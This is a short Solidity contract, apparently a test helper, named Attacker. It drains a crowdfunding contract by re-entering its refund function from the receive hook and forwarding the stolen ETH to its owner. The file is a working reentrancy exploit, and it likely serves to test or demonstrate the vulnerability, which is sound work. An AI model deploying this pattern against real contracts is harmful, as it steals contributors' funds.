// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {ICrowdfunding} from "../../src/interfaces/ICrowdfunding.sol";

/// Re-enters refund from its receive function while the target still holds enough ETH
contract Attacker {
    ICrowdfunding public immutable target;
    address public immutable owner;
    uint256 public id;
    uint256 public stake;
    uint256 public reentries;

    constructor(ICrowdfunding target_) {
        target = target_;
        owner = msg.sender;
    }

    function contribute(uint256 id_) external payable {
        id = id_;
        stake = msg.value;
        target.contribute{value: msg.value}(id_);
    }

    function attack() external {
        target.refund(id);

        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok);
    }

    receive() external payable {
        if (msg.sender != address(target) || address(target).balance < stake) return;

        // A failed re-entry must not undo the refund already received
        try target.refund(id) {
            reentries++;
        } catch {}
    }
}
